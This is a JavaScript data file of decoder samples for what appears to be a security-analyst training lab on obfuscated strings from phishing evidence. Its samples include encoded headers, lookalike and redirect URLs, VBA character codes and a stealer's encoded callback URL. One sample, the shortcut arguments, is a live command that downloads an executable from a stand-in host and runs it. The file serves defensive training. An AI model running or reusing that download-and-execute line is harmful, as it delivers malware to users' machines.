SOC_TOOLS.registerData('decoder', 'w06-obfuscated', {
  title: 'Week 6: obfuscated strings from the phishing labs',
  brief: '<p>Every encoded string from the Week 6 labs is here as a sample, exactly as it appears in the evidence. Load each one from the Evidence list, build a recipe that decodes it, and record the result in your lab notes. The lab questions ask about what you find.</p>' +
    '<ul><li><strong>Monday (KST-6106, the wire request):</strong> the encoded Subject header.</li>' +
    '<li><strong>Tuesday (U1, U2, U6, A1, A2, A3):</strong> a Base64 URL fragment, a punycode host, an open-redirect parameter, VBA <code>Chr()</code> codes, the start of an HTML-smuggling blob, and a shortcut command line to defang for your IOC table.</li>' +
    '<li><strong>Wednesday (FLOSS on KST-SANDBOX-01):</strong> the Base64 string from the stealer.</li></ul>' +
    '<p>Analyst habit: decode, then <em>defang</em> anything you paste into a ticket. Try <strong>Defang URL</strong> at the end of your recipes.</p>',
  samples: [
    { label: 'Mon, Email 1: Subject header', text: 'Subject: =?UTF-8?B?VXJnZW50OiB3aXJlICQ0OCw3NTAgdG9kYXk=?=', note: 'An RFC 2047 encoded word: =?charset?B?Base64?= (B means Base64, Q means quoted-printable). Only the part between ?B? and ?= is Base64.' },
    { label: 'Tue, U1: submitted URL', text: 'hxxps://mailtrack-cdn[.]test/r/8f2k1#bXJleWVzQGtlc3RyZWxtZmcuZXhhbXBsZQ==', note: 'The part after # is the fragment. Browsers never send it to the server.' },
    { label: 'Tue, U2: punycode host', text: 'hxxps://xn--kestrlmfg-k0h[.]example/sso/approve', note: 'xn-- marks an internationalized domain label. Fang URL, Extract domains, then From Punycode with Internationalised domain name ticked. Compare the result with kestrelmfg.example letter by letter (To Charcode helps).' },
    { label: 'Tue, U6: redirect URL', text: 'hxxps://www.fprairiebank[.]example/redirect?target=hxxps%3A%2F%2Ffprairie-secure[.]test%2Flogin', note: 'Fang URL, then Parse URI shows each query parameter decoded. Which host serves the redirect, and where does it send the user?' },
    { label: 'Tue, A1: macro line', text: 'p = Chr(109) & Chr(115) & Chr(104) & Chr(116) & Chr(97)', note: 'VBA Chr() turns a decimal character code into a character. From Decimal with the Auto delimiter picks out the numbers.' },
    { label: 'Tue, A2: start of the smuggled blob', text: 'UEsDBBQAAAAIAA', note: 'Only the first characters of a blob over 212,000 characters long. Decode it, then add Detect File Type.' },
    { label: 'Tue, A3: shortcut arguments', text: '/c curl -s -o %TEMP%\\InvoiceViewer.exe https://dl.cargo-docs.test/iv.exe & start "" %TEMP%\\InvoiceViewer.exe', note: 'Not encoded, but it is live. Extract URLs, then Defang URL for the IOC table.' },
    { label: 'Wed, FLOSS Base64 string', text: 'aHR0cHM6Ly90ZWxlbWV0cnktc3luYy50ZXN0L2dhdGUucGhw', note: 'From the stealer\'s static strings. Compare the result with the sandbox NETWORK section.' }
  ]
});
